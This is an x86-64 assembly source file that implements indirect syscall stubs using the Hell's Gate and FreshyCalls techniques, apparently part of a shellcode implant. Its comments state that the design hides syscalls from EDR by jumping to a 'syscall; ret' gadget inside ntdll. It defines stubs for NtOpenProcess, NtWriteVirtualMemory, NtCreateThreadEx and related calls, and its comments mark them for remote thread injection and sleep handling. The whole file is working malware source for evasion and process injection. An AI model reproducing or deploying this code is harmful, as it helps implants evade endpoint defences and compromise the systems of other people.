; Syscall.asm: Indirect syscall stubs (Hell's Gate + FreshyCalls)
;
; Each stub:
;   1. Preserves the NT calling convention: mov r10, rcx
;   2. Loads its SSN from a RIP-relative DWORD (filled by SyscallInit at startup)
;   3. Jumps to the shared "syscall; ret" gadget inside ntdll (NOT inside our shellcode)
;
; The indirect JMP means the kernel / EDR sees RIP pointing to ntdll's
; text section: indistinguishable from a legitimate ntdll syscall stub.
;
; SyscallInit() (in Syscall.c) fills:
;   SysGadget        : VA of the first "0F 05 C3" (syscall; ret) found in ntdll
;   Sys<Name>_Ssn    : System Service Number for each function
;
; All data (SysGadget, per-stub Ssn slots) lives in .text$B alongside the
; code so that extract.py includes it in the final shellcode image.

bits    64
default rel

section .text$B

; ---- Shared gadget pointer -----------------------------------------
; Filled at init time with the address of a "syscall; ret" in ntdll.
; All stubs jump here so the RIP seen by the kernel is inside ntdll.
global SysGadget
SysGadget:
    dq  0

; ---- Macro: one indirect syscall stub ------------------------------
; %1 = NT function name suffix  (e.g. NtProtectVirtualMemory)
;
; Emits:
;   Sys<Name>:         : callable function
;   Sys<Name>_Ssn:  dd : SSN slot, written by SyscallInit
%macro SYS_STUB 1
global Sys%1
global Sys%1_Ssn
Sys%1:
    mov     r10, rcx
    mov     eax, dword [rel Sys%1_Ssn]
    jmp     qword [rel SysGadget]
Sys%1_Ssn:
    dd      0
%endmacro

; ---- Stubs ---------------------------------------------------------
; Add / remove entries freely; SyscallInit resolves SSNs by EAT sort.

SYS_STUB NtProtectVirtualMemory    ; used in TaskShellEx / inject
SYS_STUB NtDelayExecution          ; used in sleep / XayahExit
SYS_STUB NtAllocateVirtualMemory   ; sleep / scoff / inject
SYS_STUB NtFreeVirtualMemory       ; sleep / scoff / inject
SYS_STUB NtCreateThreadEx          ; remote thread injection
SYS_STUB NtWriteVirtualMemory      ; remote process write
SYS_STUB NtOpenProcess             ; remote inject
SYS_STUB NtClose                   ; handle cleanup
